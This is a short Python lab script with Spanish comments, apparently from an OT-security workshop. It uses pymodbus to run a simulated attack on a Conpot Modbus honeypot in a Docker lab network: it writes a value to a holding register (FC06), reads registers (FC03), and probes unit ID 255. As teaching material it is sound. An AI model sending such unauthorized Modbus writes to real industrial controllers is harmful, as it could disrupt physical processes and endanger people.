"""Ataque simulado al honeypot Conpot (Taller 5, prácticas 6 y reto FC03): FC06 y FC03 contra Modbus.

docker run --rm --network ot-lab_ot-lab -v "<ruta>/otlab:/w" python:3.12-slim \
  sh -c "pip -q install pymodbus && python /w/attack_modbus.py 172.28.0.90 5020"
Desde el host: python attack_modbus.py 127.0.0.1 10502
"""
import sys
import datetime

from pymodbus.client import ModbusTcpClient

ip, port = sys.argv[1], int(sys.argv[2])
c = ModbusTcpClient(ip, port=port)
print(datetime.datetime.now(datetime.timezone.utc).strftime("%H:%M:%S.%f")[:-3], f"[*] Conectando al Conpot en {ip}:{port} ...")
c.connect()
print("[*] FC06: escribir 1234 en el holding register 0")
r = c.write_register(0, 1234, device_id=1)
print("   ", r, "->", "rechazada" if r.isError() else "aceptada")
print("[*] FC03: leer 5 holding registers desde 0 (reto)")
r = c.read_holding_registers(0, count=5, device_id=1)
print("   ", r, "->", "rechazada" if r.isError() else f"aceptada {r.registers}")
print("[*] FC03 con unit 255 (la plantilla default de Conpot usa slave id 255)")
r = c.read_holding_registers(0, count=5, device_id=255)
print("   ", r, "->", "rechazada" if r.isError() else f"aceptada {r.registers}")
c.close()
